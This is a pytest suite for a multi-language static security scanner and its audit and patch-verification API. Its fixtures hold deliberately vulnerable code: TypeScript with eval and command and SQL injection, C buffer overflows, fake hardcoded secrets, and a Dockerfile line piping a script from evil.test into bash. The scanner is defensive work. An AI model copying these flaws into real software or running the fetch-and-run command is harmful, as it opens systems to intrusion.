"""Tests for MultiLangScanner and multi-language /api/v1/audit pipeline."""

from __future__ import annotations

import httpx
import pytest

from app.api.main import app
from app.schemas.audit_dto import CodeLanguage
from app.security.multilang_scanner import (
    MultiLangScanner,
    detect_code_language,
    is_supported_project_file,
)


@pytest.fixture
async def api_client() -> httpx.AsyncClient:
    transport = httpx.ASGITransport(app=app)
    async with httpx.AsyncClient(
        transport=transport, base_url="http://testserver"
    ) as client:
        yield client


def test_language_detection_and_supported_file_checks() -> None:
    assert detect_code_language("app.py") == CodeLanguage.PYTHON
    assert detect_code_language("src/view.jsx") == CodeLanguage.JAVASCRIPT
    assert detect_code_language("api/handler.ts") == CodeLanguage.TYPESCRIPT
    assert detect_code_language("migrations/001.sql") == CodeLanguage.SQL
    assert detect_code_language("deploy/k8s.yaml") == CodeLanguage.YAML
    assert detect_code_language("config/settings.json") == CodeLanguage.JSON
    assert detect_code_language("infra/Dockerfile") == CodeLanguage.DOCKERFILE
    assert detect_code_language("Dockerfile.prod") == CodeLanguage.DOCKERFILE
    assert detect_code_language(".env") == CodeLanguage.DOTENV
    assert detect_code_language(".env.production") == CodeLanguage.DOTENV
    assert detect_code_language("unknown.txt") == CodeLanguage.PYTHON

    assert is_supported_project_file("backend/app.py") is True
    assert is_supported_project_file("Dockerfile") is True
    assert is_supported_project_file(".env.local") is True
    assert is_supported_project_file("web/index.tsx") is True
    assert is_supported_project_file("assets/logo.png") is False
    assert is_supported_project_file("README.md") is False


def test_js_ts_static_scanner_rules_and_patch_validation() -> None:
    scanner = MultiLangScanner()
    vuln_ts = (
        'import { execSync } from "child_process";\n'
        'const JWT_SECRET = "super_hardcoded_secret_value_99";\n'
        "export function bad(req: any, res: any, db: any, el: any) {\n"
        "  eval(req.body.expr);\n"
        "  execSync(`ping -c 1 ${req.query.host}`);\n"
        "  db.query(`SELECT * FROM users WHERE id = ${req.params.id}`);\n"
        "  el.innerHTML = req.query.bio;\n"
        "  const x = ({} as any).__proto__;\n"
        "  fs.readFileSync(path.join('/data', req.query.f));\n"
        "  return x;\n"
        "}\n"
    )
    findings = scanner.scan(vuln_ts, "bad.ts")
    cwes = {f.cwe_id for f in findings}
    assert {"CWE-95", "CWE-78", "CWE-89", "CWE-79", "CWE-1321", "CWE-22", "CWE-798"} <= cwes

    # Patch validation catches syntax error, hallucinated npm package, and clean safe patch
    bad_syntax = scanner.validate_patch("function broken( { return 1;", "bad.ts")
    assert bad_syntax.ast_valid is False
    assert bad_syntax.syntax_error is not None

    hallucinated = scanner.validate_patch(
        'import evilPkg from "not-a-vetted-hallucinated-pkg";\nexport const ok = 1;\n',
        "bad.ts",
    )
    assert hallucinated.ast_valid is True
    assert "not-a-vetted-hallucinated-pkg" in hallucinated.flagged_imports

    clean = scanner.validate_patch(
        'import crypto from "crypto";\nexport function ok(v: string) { return crypto.createHash("sha256").update(v).digest("hex"); }\n',
        "bad.ts",
    )
    assert clean.ast_valid is True
    assert clean.flagged_imports == []
    assert clean.dangerous_calls == []


def test_sql_dockerfile_dotenv_yaml_json_scanners() -> None:
    scanner = MultiLangScanner()

    sql_findings = scanner.scan(
        "GRANT ALL PRIVILEGES ON db.* TO PUBLIC;\n"
        "CREATE USER admin IDENTIFIED BY 'HardcodedPass123';\n"
        "EXEC('SELECT * FROM users WHERE name = ' + @name);\n",
        "init.sql",
    )
    assert {"CWE-269", "CWE-798", "CWE-89"} <= {f.cwe_id for f in sql_findings}

    df_findings = scanner.scan(
        "FROM python:latest\n"
        "USER root\n"
        "ENV API_KEY=sk-live-1234567890abcdef123456\n"
        "RUN curl -s https://evil.test/s.sh | bash\n"
        "ADD https://evil.test/bin /app/bin\n",
        "Dockerfile",
    )
    assert {"CWE-250", "CWE-798", "CWE-829"} <= {f.cwe_id for f in df_findings}
    assert scanner.validate_patch("RUN echo hi", "Dockerfile").ast_valid is False

    env_findings = scanner.scan(
        "DEBUG=true\n"
        "DATABASE_URL=postgresql://admin:RealPass99@db:5432/prod\n"
        "OPENAI_API_KEY=sk-proj-secretValue1234567890abcd\n"
        "NODE_TLS_REJECT_UNAUTHORIZED=0\n",
        ".env",
    )
    assert {"CWE-798", "CWE-489"} <= {f.cwe_id for f in env_findings}
    assert scanner.validate_patch("INVALID_LINE_NO_EQUALS", ".env").ast_valid is False

    yaml_findings = scanner.scan(
        "debug: true\n"
        "privileged: true\n"
        "verify: false\n"
        "api_key: super_secret_yaml_key_987\n",
        "deploy.yaml",
    )
    assert {"CWE-798", "CWE-250", "CWE-295", "CWE-489"} <= {f.cwe_id for f in yaml_findings}
    assert scanner.validate_patch("\tbad_tab: true\n", "deploy.yaml").ast_valid is False

    json_findings = scanner.scan(
        '{"debug": true, "rejectUnauthorized": false, "api_key": "live_secret_json_999"}\n',
        "app.json",
    )
    assert {"CWE-798", "CWE-295", "CWE-489"} <= {f.cwe_id for f in json_findings}
    assert scanner.validate_patch("{invalid json", "app.json").ast_valid is False
    assert scanner.validate_patch('{"debug": false}', "app.json").ast_valid is True


@pytest.mark.asyncio
async def test_multilang_end_to_end_audit_api(api_client: httpx.AsyncClient) -> None:
    presets = (await api_client.get("/api/v1/presets?lang=tr")).json()
    assert len(presets) >= 10

    for preset_id, expected_lang in [
        ("ts_xss_cmd", "typescript"),
        ("insecure_dockerfile", "dockerfile"),
        ("leaked_dotenv", "dotenv"),
    ]:
        preset = next(p for p in presets if p["id"] == preset_id)
        resp = await api_client.post(
            "/api/v1/audit",
            json={
                "filename": preset["filename"],
                "code": preset["code"],
                "language": "tr",
                "scan_mode": "hybrid",
            },
        )
        assert resp.status_code == 200
        body = resp.json()
        assert body["detected_language"] == expected_lang
        assert len(body["static_findings"]) >= 1
        assert len(body["analysis"]["vulnerabilities"]) >= 1
        assert body["ast_validation"]["ast_valid"] is True
        assert body["ast_validation"]["dangerous_calls"] == []
        assert body["policy_decision"]["action"] == "REQUIRE_HUMAN_REVIEW"

    # Also verify SQL, YAML, JSON, and clean JS end-to-end audits
    for fname, snippet, exp_lang, exp_action in [
        (
            "init.sql",
            "GRANT ALL PRIVILEGES ON db.* TO PUBLIC;\nCREATE USER admin IDENTIFIED BY 'Secret1234';\n",
            "sql",
            "REQUIRE_HUMAN_REVIEW",
        ),
        (
            "deploy.yaml",
            "debug: true\nprivileged: true\nverify: false\napi_key: super_secret_yaml_key_99\n",
            "yaml",
            "REQUIRE_HUMAN_REVIEW",
        ),
        (
            "config.json",
            '{"debug": true, "rejectUnauthorized": false, "api_key": "live_json_secret_99"}\n',
            "json",
            "REQUIRE_HUMAN_REVIEW",
        ),
        (
            "clean.js",
            "export function sum(a, b) { return a + b; }\n",
            "javascript",
            "ALLOW",
        ),
        (
            "auth_parser.c",
            '#include <stdio.h>\n#include <string.h>\nvoid f(const char *s) { char b[32]; strcpy(b, s); printf(b); }\n',
            "cpp",
            "REQUIRE_HUMAN_REVIEW",
        ),
    ]:
        r = await api_client.post(
            "/api/v1/audit",
            json={"filename": fname, "code": snippet, "language": "en"},
        )
        assert r.status_code == 200
        b = r.json()
        assert b["detected_language"] == exp_lang
        assert b["ast_validation"]["ast_valid"] is True
        assert b["policy_decision"]["action"] == exp_action


@pytest.mark.asyncio
async def test_cpp_buffer_overflow_scan_and_hitl_verify(api_client) -> None:
    """C/C++ scanner detects CWE-120/CWE-134/CWE-78, synthesizes bounded fix, and verifies Before->After."""
    scanner = MultiLangScanner()
    vuln_c = (
        "#include <stdio.h>\n"
        "#include <string.h>\n"
        "#include <stdlib.h>\n"
        "/* block comment with strcpy(a,b) should be ignored\n"
        "   gets(buf); */\n"
        "void handle(const char *in) {\n"
        "    char buf[32];\n"
        "    gets(buf);\n"
        "    strcpy(buf, in);\n"
        "    strcat(buf, in);\n"
        "    sprintf(buf, \"%s\", in);\n"
        "    scanf(\"%s\", buf);\n"
        "    printf(buf);\n"
        "    system(buf);\n"
        "}\n"
    )
    findings = scanner.scan(vuln_c, "legacy.cpp")
    cwes = {f.cwe_id for f in findings}
    assert {"CWE-120", "CWE-134", "CWE-78"}.issubset(cwes)

    # Full audit + HITL verify loop on preset-like C file
    c_code = (
        "#include <stdio.h>\n"
        "#include <string.h>\n\n"
        "void parse_username(const char *input) {\n"
        "    char buf[32];\n"
        "    strcpy(buf, input);\n"
        "    printf(buf);\n"
        "}\n"
    )
    audit_res = await api_client.post(
        "/api/v1/audit",
        json={"filename": "auth_parser.c", "code": c_code, "language": "tr"},
    )
    assert audit_res.status_code == 200
    body = audit_res.json()
    assert body["detected_language"] == "cpp"
    assert body["policy_decision"]["action"] == "REQUIRE_HUMAN_REVIEW"
    patched_c = body["analysis"]["patched_code"]
    assert "snprintf" in patched_c
    assert 'printf("%s", buf)' in patched_c

    # Verify Before -> After HITL transition
    verify_res = await api_client.post(
        "/api/v1/verify-patch",
        json={
            "filename": "auth_parser.c",
            "original_code": c_code,
            "patched_code": patched_c,
            "human_approved": True,
            "reviewer_note": "Verified bounded snprintf and constant printf format",
            "language": "tr",
        },
    )
    assert verify_res.status_code == 200
    vbody = verify_res.json()
    assert vbody["before_finding_count"] >= 2
    assert vbody["after_finding_count"] == 0
    assert vbody["verification_passed"] is True
    assert vbody["after_policy_action"] == "ALLOW"
